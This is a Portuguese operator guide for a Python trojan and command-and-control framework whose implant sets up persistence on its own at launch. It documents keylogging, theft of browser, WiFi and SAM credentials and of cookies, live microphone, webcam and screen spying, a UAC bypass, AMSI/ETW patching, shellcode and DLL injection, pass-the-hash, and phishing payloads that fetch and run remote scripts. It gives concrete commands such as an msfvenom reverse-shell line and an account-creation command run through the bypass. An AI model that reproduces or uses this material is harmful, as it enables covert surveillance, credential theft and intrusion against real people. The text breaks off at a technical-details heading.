# TROJAN C2 FRAMEWORK - GUIA COMPLETO

## by KLSA

---

# Indice

1. [Visao Geral](#visao-geral)
2. [Arquitetura](#arquitetura)
3. [Requisitos e Dependencias](#requisitos-e-dependencias)
4. [Configuracao](#configuracao)
5. [Como Iniciar](#como-iniciar)
6. [Menu de Sessoes](#menu-de-sessoes)
7. [Todos os Comandos](#todos-os-comandos)
   - [Persistencia](#persistencia)
   - [Keylogger](#keylogger)
   - [Transferencia de Arquivos](#transferencia-de-arquivos)
   - [Reconhecimento (Recon)](#reconhecimento-recon)
   - [Audio e Video](#audio-e-video)
   - [Exploracao (Exploitation)](#exploracao-exploitation)
   - [Movimento Lateral](#movimento-lateral)
   - [Phishing](#phishing)
   - [Relatorio](#relatorio)
   - [Sistema](#sistema)
   - [Shell Commands](#shell-commands)
8. [Criptografia C2](#criptografia-c2)
9. [Detalhes Tecnicos](#detalhes-tecnicos)
10. [Troubleshooting](#troubleshooting)

---

## Visao Geral

Este e um framework C2 (Command & Control) completo desenvolvido em Python para operacoes de Red Team. Ele consiste em dois componentes principais:

- **`connect(C).py`** - O **servidor/operador** (C2 Server) que voce roda na sua maquina
- **`edge(C).py`** - O **cliente/agente** (implant) que roda na maquina alvo

O framework permite controle total remoto do alvo com comunicacao criptografada AES-256-GCM, incluindo captura de credenciais, keylogging, streaming de audio/video em tempo real, escalacao de privilegios, movimento lateral e muito mais.

---

## Arquitetura

```
┌─────────────────────────┐         TCP (AES-256-GCM)         ┌─────────────────────────┐
│    SERVIDOR (Operador)  │ ◄──────────────────────────────── │    CLIENTE (Agente)     │
│     connect(C).py       │                                    │      edge(C).py         │
│                         │                                    │                         │
│  - Escuta na porta 443  │         Porta 443                  │  - Conecta ao servidor  │
│  - Menu de sessoes      │ ──────────────────────────────── ► │  - Executa comandos     │
│  - Envia comandos       │                                    │  - Envia respostas      │
│  - Recebe dados         │                                    │  - Coleta informacoes   │
│  - Gera relatorios      │                                    │  - Persistencia         │
│  - Phishing (local)     │                                    │  - Keylogger            │
└─────────────────────────┘                                    └─────────────────────────┘
```

### Fluxo de Conexao

1. O **servidor** (`connect(C).py`) inicia e fica escutando na porta configurada
2. O **cliente** (`edge(C).py`) conecta ao servidor e envia um pacote `[HELLO]` com hostname, OS e username
3. Ambos realizam o **handshake ECDH** para trocar chaves criptograficas
4. Toda comunicacao passa a ser criptografada com **AES-256-GCM**
5. O operador seleciona a sessao e comeeca a enviar comandos

---

## Requisitos e Dependencias

### Python
- Python 3.10+ (testado com Python 3.14)

### Bibliotecas (pip install)

| Pacote | Uso | Necessario em |
|--------|-----|---------------|
| `cryptography` | AES-256-GCM, ECDH, HKDF, DES/RC4 | Servidor + Cliente |
| `pynput` | Keylogger (captura de teclas) | Cliente |
| `mss` | Screenshot e screen stream | Cliente |
| `Pillow` | Manipulacao de imagens (screenshot, webcam, viewer) | Servidor + Cliente |
| `numpy` | Processamento de audio (buffer para sounddevice) | Servidor |
| `sounddevice` | Reproducao de audio em tempo real (mic/screen) | Servidor |
| `opencv-python` | Captura de webcam | Cliente |
| `impacket` | Pass-the-Hash (SMBConnection, DCERPC) | Cliente |
| `cffi` | Dependencia do sounddevice | Servidor |
| `pycparser` | Dependencia do cffi | Servidor |
| `six` | Dependencia do pynput | Cliente |

### Instalar tudo de uma vez:

```bash
pip install cryptography pynput mss Pillow numpy sounddevice opencv-python impacket
```

> **NOTA:** Ambos os codigos agora verificam automaticamente se as dependencias estao instaladas ao iniciar. Se alguma estiver faltando, eles instalam sozinhos com barra de progresso. Voce nao precisa instalar manualmente!

### Bibliotecas nativas do Python (nao precisa instalar):
- `os`, `sys`, `socket`, `threading`, `subprocess`, `struct`, `hashlib`, `json`, `base64`
- `ctypes` (Windows API calls)
- `winreg` (Registry - Windows only)
- `sqlite3` (leitura de bancos do Chrome)
- `shutil`, `tempfile`, `concurrent.futures`
- `tkinter` (viewer do screen stream)
- `wave`, `io`

---

## Configuracao

### No Cliente (`edge(C).py`)

Altere as seguintes variaveis no inicio do arquivo:

```python
IP = "192.168.15.51"    # IP do servidor C2
PORT = 443              # Porta do servidor C2
```

- `IP` = O IP da maquina onde o `connect(C).py` esta rodando
- `PORT` = A porta que o servidor esta escutando (padrao: 443)

### No Servidor (`connect(C).py`)

```python
HOST = "0.0.0.0"       # Escuta em todas as interfaces
PORT = 443              # Porta de escuta
```

- `HOST = "0.0.0.0"` significa que aceita conexoes de qualquer interface de rede
- `PORT` = Deve ser a mesma porta configurada no cliente

### Pastas criadas automaticamente pelo servidor:

| Pasta | Conteudo |
|-------|----------|
| `keylog_dumps/` | Arquivos de keylog salvos |
| `downloads/` | Arquivos baixados do alvo |
| `screenshots/` | Screenshots capturadas |
| `audio_captures/` | (legado) capturas de audio |
| `reports/` | Relatorios HTML gerados |
| `phishing_payloads/` | Payloads de phishing gerados |

---

## Como Iniciar

### 1. Iniciar o Servidor (sua maquina)

```bash
python connect(C).py
```

Voce vera o banner:
```
╔══════════════════════════════════════════════════════════════════════╗
║                  TROJAN COMMAND & CONTROL CENTER                     ║
║                               by KLSA                                ║
╚══════════════════════════════════════════════════════════════════════╝

[!] Escutando em 0.0.0.0:443
[!] Aguardando conexoes ...
```

### 2. Executar o Cliente (maquina alvo)

```bash
python edge(C).py
```

O cliente automaticamente:
1. Configura persistencia (copia para AppData e adiciona ao registro)
2. Conecta ao servidor no IP/porta configurados
3. Envia informacoes do sistema (hostname, OS, username)
4. Realiza handshake criptografico
5. Fica em loop aguardando comandos

### 3. No servidor, voce vera:

```
[+] Nova conexao: usuario@DESKTOP-ABC (192.168.15.100) [Windows] [AES-256]
[!] Digite 'refresh' ou pressione Enter para atualizar a lista
```

---

## Menu de Sessoes

Quando o servidor tem clientes conectados, voce ve a tabela de sessoes:

```
===============================================================================================
  #     USUARIO         HOSTNAME           IP                 OS         CRYPTO     HORA
===============================================================================================
  1     admin           DESKTOP-PC         192.168.15.100     Windows    AES-256    14:30:22
  2     user            LAPTOP-01          192.168.15.101     Windows    AES-256    14:35:10
===============================================================================================
  Total: 2 cliente(s)
```

### Comandos do Menu de Sessoes:

| Comando | Acao |
|---------|------|
| `1`, `2`, etc. | Seleciona o cliente pelo numero |
| `refresh` ou `r` | Atualiza a lista de clientes |
| `Enter` (vazio) | Atualiza a lista |
| `kill` | Desconecta um cliente especifico |
| `quit` ou `q` | Fecha o servidor |

---

## Todos os Comandos

Depois de selecionar um cliente, voce entra no shell interativo:

```
admin@192.168.15.100 >
```

### Persistencia

#### `/persistence status`
**O que faz:** Verifica se a persistencia esta ativa no alvo.

**Como funciona:** No Windows, verifica se existe uma entrada no registro em `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` com o nome do programa. No Linux, verifica se existe uma entrada no crontab.

**Exemplo:**
```
admin@192.168.15.100 > /persistence status
[+] Persistencia esta ativa
```

#### `/persistence setup`
**O que faz:** Configura persistencia para o agente iniciar automaticamente com o sistema.

**Como funciona:**
- **Windows:** Copia o executavel para `%APPDATA%\Microsoft\Windows\` e adiciona ao registro `Run`
- **Linux:** Copia para `~/.wannacry/` e adiciona ao crontab com `@reboot`

**Exemplo:**
```
admin@192.168.15.100 > /persistence setup
[+] Persistencia configurada com sucesso
```

---

### Keylogger

#### `/keylog start`
**O que faz:** Inicia a captura de todas as teclas digitadas pelo usuario alvo.

**Como funciona:** Usa a biblioteca `pynput` para registrar um listener de teclado. Cada tecla pressionada e armazenada em um buffer. Teclas especiais sao formatadas (ex: `[ENTER]`, `[TAB]`, `[APAGADO]` para backspace).

**Exemplo:**
```
admin@192.168.15.100 > /keylog start
[!] Keylogger foi ativado
```

#### `/keylog stop`
**O que faz:** Para o keylogger.

#### `/keylog dump`
**O que faz:** Mostra todas as teclas capturadas desde o ultimo dump e limpa o buffer.

**Exemplo:**
```
admin@192.168.15.100 > /keylog dump
[+] Keylog capturado as 2026-04-04 14:30:22:
senha123[ENTER]www.google.com[ENTER]pesquisa importante[ENTER]
```
Apos o dump, o servidor pergunta se voce quer salvar em arquivo. Os arquivos sao salvos em `keylog_dumps/`.

#### `/keylog status`
**O que faz:** Mostra se o keylogger esta ativo ou parado.

#### Auto-send
Quando o buffer atinge 500 teclas, o keylogger envia automaticamente os dados para o servidor (marcado com `[AUTO-SEND]`).

---

### Transferencia de Arquivos

#### `/download "<caminho_remoto>"`
**O que faz:** Baixa um arquivo da maquina alvo para o servidor.

**Como funciona:** O cliente le o arquivo, converte para base64 e envia entre marcadores `[FILE_START]` e `[FILE_END]`. O servidor decodifica e salva em `downloads/`.

**Exemplo:**
```
admin@192.168.15.100 > /download "C:\Users\admin\Desktop\documento.pdf"
  Download [########################################] 100% (43.8KB/43.8KB)
[+] File downloaded: downloads/documento_20260404_143022.pdf
```

> **Barra de progresso em tempo real!** O download agora mostra uma barra colorida que se atualiza conforme os dados chegam.

#### `/upload "<arquivo_local>" "<caminho_remoto>"`
**O que faz:** Envia um arquivo do servidor para a maquina alvo.

**Como funciona:** O servidor le o arquivo local, codifica em base64 e envia em chunks com barra de progresso. O cliente decodifica e salva no caminho especificado.

**Exemplo:**
```
admin@192.168.15.100 > /upload "payload.exe" "C:\Users\admin\Desktop\update.exe"
[+] Uploading payload.exe (45032 bytes) ...
  Upload [########################################] 100% (43.8KB/43.8KB)
[+] Upload concluido: C:\Users\admin\Desktop\update.exe
```

> **Barra de progresso em tempo real!** O upload tambem mostra progresso enquanto envia.

---

### Reconhecimento (Recon)

#### `/sysinfo`
**O que faz:** Coleta informacoes completas do sistema alvo.

**Informacoes coletadas:**
- Hostname, usuario, SO, diretorio atual, home
- Informacoes do `systeminfo` (Windows) ou `uname -a` (Linux)
- IP local
- Privilegios do usuario (`whoami /priv` no Windows, `id` + `sudo -l` no Linux)

**Exemplo:**
```
admin@192.168.15.100 > /sysinfo
[+] Hostname: DESKTOP-PC
[+] Usuario: admin
[+] SO: Windows (win32)
[+] Diretorio Atual: C:\Users\admin
[+] IP Local: 192.168.15.100
[+] Privilegios:
SeShutdownPrivilege   Desligar o sistema   Desabilitado
...
```

#### `/ps`
**O que faz:** Lista todos os processos em execucao no alvo.

**Como funciona:** Executa `tasklist` (Windows) ou `ps aux` (Linux) e formata a saida.

**Exemplo:**
```
admin@192.168.15.100 > /ps
[+] Total de processos: 142

  PID          MEMORIA   PROCESSO
  --------------------------------------------------
  4            24 K      System
  636          5.120 K   svchost.exe
  ...
```

#### `/av`
**O que faz:** Detecta antivirus e EDR instalados no alvo.

**Como funciona:** Compara os processos em execucao contra um dicionario de ~40 AV/EDR conhecidos (Windows Defender, CrowdStrike, SentinelOne, Cylance, Carbon Black, Bitdefender, ESET, Kaspersky, McAfee, Sophos, etc.). Tambem consulta o Windows Security Center via WMI e verifica o status do firewall.

**Exemplo:**
```
admin@192.168.15.100 > /av
[+] AV/EDR DETECTADOS (2):
  [!] Windows Defender                    (MsMpEng.exe)
  [!] Windows Security Center             (SecurityHealthService.exe)

[+] FIREWALL STATUS:
  [!] Domain Profile State ON
  [!] Private Profile State ON
  [!] Public Profile State ON
```

#### `/creds`
**O que faz:** Coleta TODAS as credenciais disponiveis na maquina alvo.

**Fontes de credenciais:**

1. **WiFi** - Extrai senhas de todas as redes WiFi salvas usando `netsh wlan show profile key=clear`

2. **Browsers (Chrome, Edge, Brave, Opera)** - Extrai senhas salvas dos navegadores Chromium:
   - Le a chave de criptografia do arquivo `Local State`
   - Descriptografa a chave via DPAPI (`CryptUnprotectData`)
   - Copia o banco `Login Data` (SQLite3)
   - Descriptografa cada senha com AES-256-GCM usando a chave extraida

3. **Windows Credential Manager** - Usa a API `CredEnumerateW` via ctypes para listar todas as credenciais salvas (Generic, Domain, Certificate)

4. **SAM Hashes** - Extrai hashes NTLM do banco SAM do Windows:
   - Salva os hives SYSTEM e SAM via `reg save`
   - Parseia os arquivos binarios de registro (formato `regf`)
   - Extrai a boot key do hive SYSTEM
   - Descriptografa a SAM key
   - Extrai o hash NT de cada usuario
   - **Tenta crackar** automaticamente usando uma lista de ~150 senhas comuns + variacoes do nome de usuario
   - Limpa os arquivos temporarios

**Exemplo:**
```
admin@192.168.15.100 > /creds
[+] WiFi Credentials:

  REDE                           SENHA
  --------------------------------------------------
  MinhaRedeWiFi                  senha_wifi_123
  CafeAberto                     (aberta/sem senha)

[+] Chrome Credentials:

  URL                                                USUARIO                        SENHA
  ------------------------------------------------------------------------------------------
  https://facebook.com                               user@email.com                 minhasenha123

[+] Windows Credential Manager (15 entradas):

  [TIPO]       ALVO                                     USUARIO                   SENHA
  ------------------------------------------------------------------------------------------------
  [Generic   ] MicrosoftAccount:user@outlook.com         user@outlook.com          ***

========== SAM HASHES ==========
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
admin:1001:aad3b435b51404eeaad3b435b51404ee:a87f3a337d73085c45f9416be5787d86

[+] CRACKED: admin -> password123
```

> **IMPORTANTE:** A extracao de SAM requer privilegios de Administrador.

#### `/cookies`
**O que faz:** Extrai cookies salvos dos navegadores Chromium (Chrome, Edge, Brave, Opera).

**Como funciona:** Similar a extracao de senhas - copia o banco `Cookies`, descriptografa os valores usando a chave do `Local State` + DPAPI + AES-GCM.

**Exemplo:**
```
admin@192.168.15.100 > /cookies
[+] Chrome Cookies:

  HOST                                     NOME                 VALOR
  ---------------------------------------------------------------------------------
  .google.com                              NID                  511=abc...
  .facebook.com                            c_user               10000123
  .facebook.com                            xs                   28:abc...
```

#### `/privesc`
**O que faz:** Verifica 8 vetores de escalacao de privilegios no alvo.

**Verificacoes realizadas:**

| # | Verificacao | O que detecta |
|---|-------------|---------------|
| 1 | Status de Admin | Se o usuario atual ja e administrador |
| 2 | Unquoted Service Paths | Servicos com caminhos sem aspas (permite hijacking) |
| 3 | AlwaysInstallElevated | Se MSI pode ser instalado com privilegios elevados |
| 4 | Weak Service Permissions | Servicos com permissoes de escrita para todos |
| 5 | Writable Scheduled Tasks | Tarefas agendadas com executaveis que podem ser sobrescritos |
| 6 | Credenciais em variaveis de ambiente | Passwords em env vars |
| 7 | Token Privileges perigosos | SeImpersonate, SeAssignPrimaryToken, etc. |
| 8 | AutoLogon Credentials | Senhas salvas no registro do AutoLogon |

**Exemplo:**
```
admin@192.168.15.100 > /privesc
[1/8] Admin Status: NAO e administrador

[2/8] Unquoted Service Paths:
  [!] VulnService -> C:\Program Files\Vuln App\service.exe

[3/8] AlwaysInstallElevated: NAO habilitado

[7/8] Token Privileges:
  [!] SeImpersonatePrivilege -> Potato attack possivel!
```

#### `/screenshot`
**O que faz:** Captura uma screenshot da tela do alvo.

**Como funciona:** Usa a biblioteca `mss` para capturar a tela, converte para PNG, codifica em base64 e envia. O servidor salva em `screenshots/` e abre automaticamente no viewer.

**Exemplo:**
```
admin@192.168.15.100 > /screenshot
[+] Screenshot salvo: screenshots/screenshot_20260404_143022.png
[+] Imagem aberta no viewer
```

#### `/screenstream start [segundos]`
**O que faz:** Inicia stream da tela do alvo em tempo real com audio do sistema.

**Como funciona:**
- Captura frames da tela via `mss` no intervalo configurado (padrao: 0.5s)
- Se disponivel, captura audio do sistema via dispositivo loopback (Stereo Mix)
- Frames sao enviados como JPEG base64 entre marcadores `[FRAME]...[/FRAME]`
- Audio enviado entre `[AUDIO]...[/AUDIO]`
- O servidor abre uma janela Tkinter para exibir os frames
- Audio e reproduzido em tempo real via `sounddevice.OutputStream`

**Exemplo:**
```
admin@192.168.15.100 > /screenstream start 0.3
[+] Screen stream iniciado (intervalo: 0.3s)
[+] Audio do sistema detectado (rate: 44100, channels: 2)
[!] Feche a janela para parar o stream
```

> **Dica:** Para ter audio no screenstream, o alvo precisa ter o "Stereo Mix" habilitado nas configuracoes de som.

#### `/screenstream stop`
**O que faz:** Para o stream da tela.

#### `/local_scan <base_ip>`
**O que faz:** Escaneia a rede local em busca de hosts ativos.

**Como funciona:** Faz scan TCP nas portas 445 (SMB) e 135 (RPC) em todos os IPs do range /24, usando 100 threads simultaneas.

**Exemplo:**
```
admin@192.168.15.100 > /local_scan 192.168.15
[+] Hosts ativos:    [ portas abertas ]
[+] 192.168.15.1        445
[+] 192.168.15.50       445
[+] 192.168.15.100      135
```

---

### Audio e Video

#### `/mic start`
**O que faz:** Inicia escuta do microfone do alvo em TEMPO REAL.

**Como funciona:**
- O cliente abre o microfone via `sounddevice.InputStream`
- Captura audio em chunks e envia como base64 entre `[MIC_FRAME]...[/MIC_FRAME]`
- O servidor recebe e reproduz instantaneamente via `sounddevice.OutputStream`
- Voce ouve o audio do microfone do alvo em tempo real na sua caixa de som

**Exemplo:**
```
admin@192.168.15.100 > /mic start
[+] Mic stream em tempo real (rate: 44100, channels: 1)
[!] Pressione Ctrl+C para parar
```

#### `/mic stop`
**O que faz:** Para a escuta do microfone. Tambem pode usar `Ctrl+C`.

#### `/webcam snap`
**O que faz:** Captura uma foto da webcam do alvo.

**Como funciona:** Usa OpenCV (`cv2.VideoCapture`) para abrir a webcam, capturar um frame, converter para JPEG e enviar.

**Exemplo:**
```
admin@192.168.15.100 > /webcam snap
[+] Webcam snapshot capturado (640x480)
```

#### `/webcam stream`
**O que faz:** Inicia stream da webcam do alvo em tempo real.

**Como funciona:** Similar ao webcam snap, mas em loop continuo. Frames JPEG sao enviados continuamente e exibidos no servidor.

#### `/webcam stop`
**O que faz:** Para o stream da webcam.

#### `/clipboard start`
**O que faz:** Inicia monitoramento do clipboard (area de transferencia) em tempo real.

**Como funciona:** Usa as APIs do Windows (`OpenClipboard`, `GetClipboardData`, `CloseClipboard`) via ctypes para verificar o clipboard a cada 2 segundos. Quando detecta uma mudanca, envia o novo conteudo para o servidor.

**Exemplo:**
```
admin@192.168.15.100 > /clipboard start
[+] Clipboard monitor iniciado

[CLIPBOARD 14:30:22] senha_copiada_123
[CLIPBOARD 14:31:05] https://link-importante.com
```

#### `/clipboard stop`
**O que faz:** Para o monitoramento do clipboard.

---

### Exploracao (Exploitation)

#### `/uac <comando>`
**O que faz:** Executa um comando com privilegios elevados, bypassando o UAC (User Account Control).

**Como funciona (Fodhelper bypass):**
1. Cria uma chave no registro: `HKCU\Software\Classes\ms-settings\Shell\Open\command`
2. Define o comando desejado como valor padrao
3. Cria o valor `DelegateExecute` vazio
4. Executa `fodhelper.exe` (que e auto-elevado pelo Windows)
5. O `fodhelper.exe` le o registro e executa o comando com privilegios de admin
6. Limpa as chaves do registro

**Exemplo:**
```
admin@192.168.15.100 > /uac "net user hacker P@ssw0rd /add"
[+] UAC bypass executado via fodhelper
[+] Comando executado com privilegios elevados
[+] Registry cleanup OK
```

> **Nota:** O usuario alvo precisa estar no grupo Administrators para o bypass funcionar.

#### `/amsi`
**O que faz:** Desabilita o AMSI (Antimalware Scan Interface) e o ETW (Event Tracing for Windows).

**Como funciona:**
1. **AMSI Bypass:** Abre `amsi.dll` em memoria, encontra a funcao `AmsiScanBuffer`, altera as permissoes de memoria para escrita (`VirtualProtect`), e escreve bytes que fazem a funcao retornar imediatamente (patch com `0xB8 0x57 0x00 0x07 0x80 0xC3`)
2. **ETW Bypass:** Faz o mesmo com `ntdll.dll` na funcao `EtwEventWrite`, patchando com `0xC3` (RET) para que eventos nao sejam mais registrados

**Exemplo:**
```
admin@192.168.15.100 > /amsi
[+] AMSI patchado com sucesso (AmsiScanBuffer neutralizado)
[+] ETW patchado com sucesso (EtwEventWrite neutralizado)
[+] Agora scripts PowerShell e .NET nao serao escaneados pelo Defender
```

> **Importante:** O patch so vale para o processo atual. Se iniciar um novo processo PowerShell, o AMSI estara ativo nele.

#### `/inject <pid> <shellcode_base64>`
**O que faz:** Injeta shellcode em um processo remoto.

**Como funciona:**
1. Abre o processo alvo com `OpenProcess` (PROCESS_ALL_ACCESS)
2. Aloca memoria no processo remoto com `VirtualAllocEx` (PAGE_EXECUTE_READWRITE)
3. Escreve o shellcode com `WriteProcessMemory`
4. Cria uma thread remota com `CreateRemoteThread` que executa o shellcode

**Exemplo:**
```
admin@192.168.15.100 > /inject 1234 /EiD5PDowAAAAEFRQVBSUVZIMdJlSItSYEiLUhhIi1IgSItyUEgPt0pKTTHJSDHA...
[+] Processo 1234 aberto com sucesso
[+] Memoria alocada: 0x1a0000
[+] Shellcode escrito (256 bytes)
[+] Thread criada: handle 0x120
```

> **Gerando shellcode com msfvenom:**
> ```bash
> msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f raw | base64 -w0
> ```

#### `/inject_dll <pid> <dll_path>`
**O que faz:** Injeta uma DLL em um processo remoto.

**Como funciona:**
1. Abre o processo alvo
2. Aloca memoria e escreve o caminho da DLL (como string)
3. Obtem o endereco de `LoadLibraryA` do `kernel32.dll`
4. Cria thread remota que chama `LoadLibraryA` com o caminho da DLL

**Exemplo:**
```
admin@192.168.15.100 > /inject_dll 1234 C:\Users\admin\malicious.dll
[+] DLL injetada com sucesso no processo 1234
```

---

### Movimento Lateral

#### `/pth <ip> <usuario> <hash_ntlm> [comando]`
**O que faz:** Executa Pass-the-Hash para autenticar em outra maquina da rede usando um hash NTLM (sem precisar da senha em texto claro).

**Como funciona:**
1. Usa a biblioteca `impacket` para estabelecer conexao SMB com o hash NTLM
2. Conecta ao servico SCM (Service Control Manager) via DCERPC
3. Cria um servico temporario que executa o comando
4. Le a saida do comando
5. Remove o servico temporario
6. Se impacket falhar, tenta fallback com `net use`

**Exemplo:**
```
admin@192.168.15.100 > /pth 192.168.15.50 administrator aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 whoami
[+] Autenticado via SMB com hash NTLM
[+] Servico criado no alvo
[+] Saida:
nt authority\system

[+] Servico removido, limpeza OK
```

#### `/socks start [porta]`
**O que faz:** Inicia um proxy SOCKS5 reverso na maquina alvo.

**Como funciona:** Abre um servidor SOCKS5 na maquina alvo (padrao: porta 1080) que implementa o protocolo SOCKS5 completo (negociacao, CONNECT, relay de dados). Voce pode configurar o seu navegador ou ferramentas para usar o proxy e rotear trafego pela maquina alvo.

**Exemplo:**
```
admin@192.168.15.100 > /socks start 9050
[+] SOCKS5 proxy iniciado na porta 9050
```

**Usando o proxy:**
```bash
# No proxychains.conf: socks5 127.0.0.1 9050
proxychains nmap -sT 10.0.0.0/24

# Ou no navegador: configurar proxy SOCKS5 -> IP_do_alvo:9050
```

#### `/socks stop`
**O que faz:** Para o proxy SOCKS5.

---

### Phishing

> **Nota:** Os comandos de phishing sao executados LOCALMENTE no servidor. Eles geram payloads que voce pode distribuir manualmente.

#### `/phish hta <url>`
**O que faz:** Gera um arquivo HTA (HTML Application) malicioso.

**Como funciona:** Cria um arquivo `.hta` que, quando aberto pela vitima, executa um PowerShell escondido que baixa e executa um script da URL fornecida.

**Exemplo:**
```
admin@192.168.15.100 > /phish hta http://192.168.15.51/payload.ps1
[+] HTA payload gerado: phishing_payloads/payload_20260404_143022.hta
[!] URL de callback: http://192.168.15.51/payload.ps1
[!] Distribua via link ou email
```

#### `/phish lnk <comando> <nome>`
**O que faz:** Gera um script PowerShell que cria um atalho `.lnk` malicioso.

**Como funciona:** O atalho parece um arquivo normal mas, quando clicado, executa `cmd.exe /c <comando>` de forma oculta.

**Exemplo:**
```
admin@192.168.15.100 > /phish lnk "powershell -ep bypass -f \\server\share\payload.ps1" Documento
[+] Script de geracao LNK salvo: phishing_payloads/gen_lnk_20260404.ps1
[!] Execute no Windows: powershell -ep bypass gen_lnk_20260404.ps1
[!] O atalho 'Documento.lnk' sera criado em phishing_payloads/
```

#### `/phish macro`
**O que faz:** Gera um template de macro VBA para documentos Office.

**Como funciona:** Gera codigo VBA com `AutoOpen` e `Document_Open` que executa PowerShell. Voce cola no Editor VBA (Alt+F11) de um documento Word/Excel e salva como `.docm`/`.xlsm`.

**Exemplo:**
```
admin@192.168.15.100 > /phish macro
[+] Macro VBA gerada: phishing_payloads/macro_20260404.vba
[!] Cole no Editor VBA do Word/Excel (Alt+F11)
[!] Salve como .docm ou .xlsm
```

---

### Relatorio

#### `/report`
**O que faz:** Gera um relatorio HTML profissional com todos os dados coletados na sessao.

**Como funciona:**
1. Verifica se ha dados coletados (de comandos como `/sysinfo`, `/creds`, `/privesc`, `/av`, `/cookies`)
2. Se nao houver dados, pergunta se quer coletar automaticamente
3. Se sim, executa automaticamente: `/sysinfo`, `/creds`, `/privesc`, `/av`, `/cookies`
4. Gera um arquivo HTML estilizado com:
   - Cabecalho com nome do framework
   - Grid de informacoes (alvo, IP, usuario, SO, data, criptografia)
   - Secoes para cada comando executado com os resultados
   - Rodape

O relatorio e salvo em `reports/report_HOSTNAME_TIMESTAMP.html`.

**Exemplo:**
```
admin@192.168.15.100 > /report
[!] Nenhum dado coletado ainda. Execute comandos como /sysinfo, /creds, /privesc primeiro.
[?] Deseja coletar automaticamente? (y/n): y
[!] Coletando dados para o relatorio...
  [>] Executando /sysinfo ...
  [+] /sysinfo coletado
  [>] Executando /creds ...
  [+] /creds coletado
  [>] Executando /privesc ...
  [+] /privesc coletado
  [>] Executando /av ...
  [+] /av coletado
  [>] Executando /cookies ...
  [+] /cookies coletado

[+] Relatorio gerado: reports/report_DESKTOP-PC_20260404_143022.html
[!] Abra no navegador para visualizar
```

> **Dica:** Abra o arquivo HTML no navegador para ver o relatorio com o design completo (fundo escuro, cores, grid responsivo).

#### `/autoreport`
**O que faz:** Coleta TUDO automaticamente e gera um relatorio HTML completo e profissional - voce nao precisa rodar nenhum comando antes.

**Como funciona:**
1. Executa automaticamente 6 comandos essenciais: `/sysinfo`, `/ps`, `/av`, `/creds`, `/cookies`, `/privesc`
2. Mostra barra de progresso enquanto coleta cada modulo
3. Conta os findings e findings criticos
4. Gera um sumario executivo automatico
5. Gera um HTML profissional com:
   - Barra colorida no topo
   - Cards de estatisticas (modulos, findings, criticos, criptografia)
   - Menu lateral com navegacao por secao (com contador de findings)
   - Sumario executivo
   - Cada secao com os resultados formatados
6. Abre o relatorio automaticamente no navegador

**Exemplo:**
```
admin@192.168.15.100 > /autoreport

  ╔════════════════════════════════════════════════╗
  ║         AUTO REPORT - Coleta Completa          ║
  ╚════════════════════════════════════════════════╝

  Coletando [##############################----------] 75% Credenciais (WiFi+Browser+SAM)

  [+] Relatorio completo gerado: reports/autoreport_DESKTOP-PC_20260404_143022.html
  [!] Abra no navegador para visualizar
```

> **Diferenca entre /report e /autoreport:**
> - `/report` usa dados ja coletados (ou pergunta se quer coletar)
> - `/autoreport` sempre roda tudo sozinho, coleta mais dados (/ps), e gera um HTML muito mais bonito com sumario, stats, sidebar navegavel

---

### Sistema

#### `cd <caminho>`
**O que faz:** Muda o diretorio de trabalho no alvo.

**Exemplo:**
```
admin@192.168.15.100 > cd C:\Users\admin\Desktop
[+] Diretorio alterado para: C:\Users\admin\Desktop
```

#### `/exit`
**O que faz:** Volta para o menu de sessoes (nao desconecta o cliente).

#### `/help` ou `/help <pagina>`
**O que faz:** Mostra o menu de ajuda **paginado** (4 paginas). Voce navega entre as paginas com:
- `N` = proxima pagina
- `P` = pagina anterior
- `A` = ver todas de uma vez
- `Q` = sair
- Ou digite o numero da pagina (1-4)

Voce tambem pode ir direto para uma pagina: `/help 3` abre a pagina 3.

#### `/clear`
**O que faz:** Limpa a tela e mostra o banner novamente.

---

### Shell Commands

Qualquer comando que nao comece com `/` e executado como um comando de shell no alvo.

**Exemplos:**
```
admin@192.168.15.100 > whoami
desktop-pc\admin

admin@192.168.15.100 > ipconfig
Windows IP Configuration
...

admin@192.168.15.100 > net user
User accounts for \\DESKTOP-PC
-------------------------------------------
admin                Administrator           Guest

admin@192.168.15.100 > dir C:\Users
 Volume in drive C has no label.
 Directory of C:\Users
...

admin@192.168.15.100 > type C:\Users\admin\Desktop\senhas.txt
...
```

---

## Criptografia C2

Toda comunicacao entre servidor e cliente e criptografada usando:

### Troca de Chaves: ECDH (Elliptic Curve Diffie-Hellman)
- Curva: **SECP384R1** (384 bits)
- Cada lado gera um par de chaves (publica/privada)
- Trocam chaves publicas
- Calculam o segredo compartilhado
- Derivam a chave AES via **HKDF** (SHA-256, 32 bytes)

### Criptografia: AES-256-GCM
- Cada mensagem usa um **nonce de 12 bytes** unico (aleatorio)
- Formato do pacote: `[4 bytes tamanho][12 bytes nonce][ciphertext + tag]`
- GCM fornece **confidencialidade** (ninguem le) e **integridade** (ninguem altera)

### Na pratica:
```
Cliente                          Servidor
  |                                  |
  |-- [pub_key_len][pub_key] ------->|  (cliente envia chave publica)
  |                                  |
  |<-- [pub_key_len][pub_key] -------|  (servidor envia chave publica)
  |                                  |
  |  (ambos calculam shared_secret)  |
  |  (HKDF -> AES key 256 bits)     |
  |                                  |
  |== [len][nonce][encrypted_data] =>|  (tudo criptografado agora)
  |<= [len][nonce][encrypted_data] ==|
```

Se o handshake falhar por algum motivo, a comunicacao cai para **texto plano** (mostrado como "PLAIN" na tabela de sessoes).

---

## Detalhes Tecnicos

### Classe `AESSocket`
Presente em ambos os arquivos. Funciona como wrapper do socket TCP:
- `handshake_client()` / `handshake_server()` - Troca de chaves ECDH
- `send(data)` - Criptografa e envia com prefixo de tamanho
- `recv()` - Recebe, decripta e retorna
- Se `self.key` e `None`, funciona como socket normal (sem criptografia)

### Parser de Registry Hive (`_RegistryHive`)
Implementacao pura em Python para ler arquivos binarios de registro do Windows (`.hiv`):
- Parseia o header `regf` (signature, offset da root key)
- Navega NK records (Named Key) e VK records (Value Key)
- Suporta subkey lists: `lf`, `lh`, `li`, `ri`
- Usado para extrair boot key do SYSTEM e hashes do SAM

### MD4 Puro (`_md4`)
Implementacao completa do algoritmo MD4 (RFC 1320) em Python puro:
- Necessario para calcular hashes NTLM
- Usado como fallback quando `hashlib.new('md4')` nao esta disponivel (comum no Python 3.10+)

### DES via TripleDES
